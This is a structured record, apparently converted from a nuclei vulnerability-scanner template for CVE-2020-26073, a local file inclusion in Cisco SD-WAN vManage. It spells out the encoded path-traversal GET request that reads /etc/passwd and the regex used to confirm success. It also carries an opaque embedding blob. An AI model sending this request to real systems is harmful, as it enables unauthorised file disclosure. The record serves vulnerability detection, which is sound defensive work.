# Slot: fbadc1e47bdb3254
## Domain
security/nuclei/high

## Invariant
Cisco SD-WAN vManage Software - Local File Inclusion

## Context
tags: cve, cve2020, cisco, lfi, vkev, vuln
cwe: 
provenance: nuclei-templates/http/cves/2020/CVE-2020-26073.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/dataservice/disasterrecovery/download/token/%2E%2E%2F%2E%2E%2F%2E%2E%2F%2Fetc%2Fpasswd']

## Gate
- status part=body values=[200] cond=or
- regex part=body values=['root:.*:0:0:'] cond=or

## Embedding
8uAH7hfj/A3z/BL0HPUAAAADEPoYAg37+gkC+AHLAQMA/Q3u+/j0AfkICPXx8Qv2Ef8R9fML7vsVBPMEERTIDwQK+fb9A+gOBhYUBQ4E7Pf/BvT9Ahf/DSPz+f0Y/OP2IP7vf+T27e4cFAL1FQgJDgDQEu4HAvIFA/QV8Aj/EAYCDvcH7gIN///z//X8CgD+CA3iC/LsBgvlDgf2HQT2Eg31/Tnu0/0S/Ov3+QLx+gXyEe4M8v/7Dgr27gLy9tcA6wIP+fvn+eIgDA4L0vDk6QgBAhEJ/uYU+B4R9Pcn7pX7+PsA+AEZ7vsRDOz/Afcj+u4R/vTmBQ39K/QG7RYVAuMS/v4fDRj8BQDbF/wL/w3t+gAAASLx8PQF+Q0E/fYZA/3xF/oGC/v++w/8B/b6A/kC+gEaCgohBv71/v0KAqMDGAn+DxLr5hYACfn0/yEW+hjo8f029/0J8xQL+gkOEAwI/RICCP78COwI9un8+xbvBeoJCB0PD93rABXxEgDv

## Metadata
- source: marked
- severity: high
